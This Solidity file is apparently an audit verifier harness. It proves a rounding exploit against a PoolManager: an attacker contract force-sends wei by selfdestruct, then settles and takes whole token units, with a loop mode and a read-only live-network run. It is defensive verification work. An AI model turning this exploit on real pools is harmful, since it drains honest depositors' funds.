// SPDX-License-Identifier: UNLICENSED
pragma solidity 0.8.26;

// Verifier harness (cycle 47, verify-precompile-sweep-1). Written from scratch; shares no code with
// the precompile-sweep unit. Actors only talk to the PoolManager through its external functions.

import {PoolManager} from "../src/PoolManager.sol";
import {IPoolManager} from "../src/interfaces/IPoolManager.sol";
import {IUnlockCallback} from "../src/interfaces/callback/IUnlockCallback.sol";
import {Currency} from "../src/types/Currency.sol";

interface IFaceToken {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}

/// Sends its whole endowment to `sink` without running any code there.
contract Pusher {
    constructor(address payable sink) payable {
        selfdestruct(sink);
    }
}

/// Honest holder of a native ERC-6909 claim. Deposits native, later burns the claim and takes native.
contract ClaimHolder is IUnlockCallback {
    IPoolManager internal immutable pm;

    constructor(IPoolManager _pm) {
        pm = _pm;
    }

    receive() external payable {}

    function deposit() external payable {
        pm.unlock(abi.encode(uint8(1), msg.value));
    }

    function withdraw(uint256 amount) external {
        pm.unlock(abi.encode(uint8(2), amount));
    }

    function claim() external view returns (uint256) {
        return pm.balanceOf(address(this), 0);
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(pm), "pm only");
        (uint8 op, uint256 amount) = abi.decode(data, (uint8, uint256));
        if (op == 1) {
            pm.sync(Currency.wrap(address(0)));
            pm.settle{value: amount}();
            pm.mint(address(this), 0, amount);
        } else {
            pm.burn(address(this), 0, amount);
            pm.take(Currency.wrap(address(0)), address(this), amount);
        }
        return "";
    }
}

/// The ordinary-account attacker. No role in the PoolManager, no pool, no token, no hook.
contract Rounder is IUnlockCallback {
    IPoolManager internal immutable pm;
    Currency internal immutable face;
    uint256 internal immutable unit; // wei of native per face unit

    uint256 public lastPaid;

    constructor(IPoolManager _pm, address _face, uint256 _unit) payable {
        pm = _pm;
        face = Currency.wrap(_face);
        unit = _unit;
    }

    receive() external payable {}

    /// One round: sync(face), push `feed` wei into the manager, settle, take `units` face units.
    function once(uint256 feed, uint256 units) external {
        pm.unlock(abi.encode(uint8(1), feed, units));
    }

    /// The feed that completes the manager's current sub-unit remainder.
    function completingFeed() public view returns (uint256) {
        return unit - (address(pm).balance % unit);
    }

    /// `n` rounds that need no pre-existing remainder: borrow 1 wei of native (creating the remainder),
    /// push 1 wei back, be credited a whole face unit, take it; repay the n wei of native at the end.
    function many(uint256 n) external {
        pm.unlock(abi.encode(uint8(2), n, uint256(0)));
    }

    function unlockCallback(bytes calldata data) external returns (bytes memory) {
        require(msg.sender == address(pm), "pm only");
        (uint8 op, uint256 a, uint256 b) = abi.decode(data, (uint8, uint256, uint256));
        if (op == 1) {
            pm.sync(face);
            new Pusher{value: a}(payable(address(pm)));
            lastPaid = pm.settle();
            pm.take(face, address(this), b);
        } else {
            Currency native = Currency.wrap(address(0));
            for (uint256 i; i < a; ++i) {
                pm.take(native, address(this), 1);
                pm.sync(face);
                new Pusher{value: 1}(payable(address(pm)));
                uint256 paid = pm.settle();
                pm.take(face, address(this), paid);
            }
            pm.sync(native);
            pm.settle{value: a}();
        }
        return "";
    }
}

/// Live read-only run. Sent as the init code of a contract-creation eth_call: the constructor deploys this
/// checkout's PoolManager, plays the scenario against the network's real face contract and returns the
/// observations in place of runtime code. Nothing is sent to the network.
contract LiveRun {
    struct Obs {
        uint256 chainId;
        uint256 faceDecimals;
        uint256 pmNative0; // manager native after the honest deposit
        uint256 pmFace0; // face.balanceOf(manager) at that point
        uint256 feed; // wei pushed by the attacker
        uint256 attacker0; // attacker native before
        uint256 attacker1; // attacker native after
        bool attackOk;
        uint256 settleCredit; // face units credited by settle in the single-round mode
        uint256 pmNative1; // manager native after the attack
        uint256 pmFace1;
        uint256 honestClaim; // honest ERC-6909 native claim after the attack
        bool fullWithdrawOk; // burn+take of the whole claim
        uint256 honestNativeAfterFull;
        bool restWithdrawOk; // if full failed: burn+take of what the manager still holds
        uint256 honestNativeEnd;
        uint256 honestClaimEnd;
        uint256 pmNativeEnd;
        uint256 attackGas; // gas used by the attacker's call (execution only)
        uint256 baseFee;
    }

    /// mode 0: single round with the completing feed. mode 1: single round, feed one wei short (control).
    /// mode 2: `rounds` self-generated rounds. mode 3: no attack (control).
    constructor(address faceAddr, uint256 unit, uint256 honestAmount, uint8 mode, uint256 rounds) payable {
        Obs memory o;
        o.chainId = block.chainid;
        IFaceToken f = IFaceToken(faceAddr);
        o.faceDecimals = f.decimals();

        PoolManager pm = new PoolManager(address(0xdead0001));
        ClaimHolder honest = new ClaimHolder(IPoolManager(address(pm)));
        honest.deposit{value: honestAmount}();
        Rounder att = new Rounder{value: 20 * unit}(IPoolManager(address(pm)), faceAddr, unit);

        o.pmNative0 = address(pm).balance;
        o.pmFace0 = f.balanceOf(address(pm));
        o.attacker0 = address(att).balance;

        o.baseFee = block.basefee;
        uint256 g = gasleft();
        if (mode == 0 || mode == 1) {
            o.feed = att.completingFeed() - (mode == 1 ? 1 : 0);
            try att.once(o.feed, 1) {
                o.attackOk = true;
                o.settleCredit = att.lastPaid();
            } catch {}
        } else if (mode == 2) {
            o.feed = rounds;
            try att.many(rounds) {
                o.attackOk = true;
            } catch {}
        }

        o.attackGas = g - gasleft();
        o.attacker1 = address(att).balance;
        o.pmNative1 = address(pm).balance;
        o.pmFace1 = f.balanceOf(address(pm));
        o.honestClaim = honest.claim();

        try honest.withdraw(o.honestClaim) {
            o.fullWithdrawOk = true;
        } catch {}
        o.honestNativeAfterFull = address(honest).balance;
        if (!o.fullWithdrawOk) {
            try honest.withdraw(address(pm).balance) {
                o.restWithdrawOk = true;
            } catch {}
        }
        o.honestNativeEnd = address(honest).balance;
        o.honestClaimEnd = honest.claim();
        o.pmNativeEnd = address(pm).balance;

        bytes memory out = abi.encode(o);
        assembly {
            return(add(out, 0x20), mload(out))
        }
    }
}
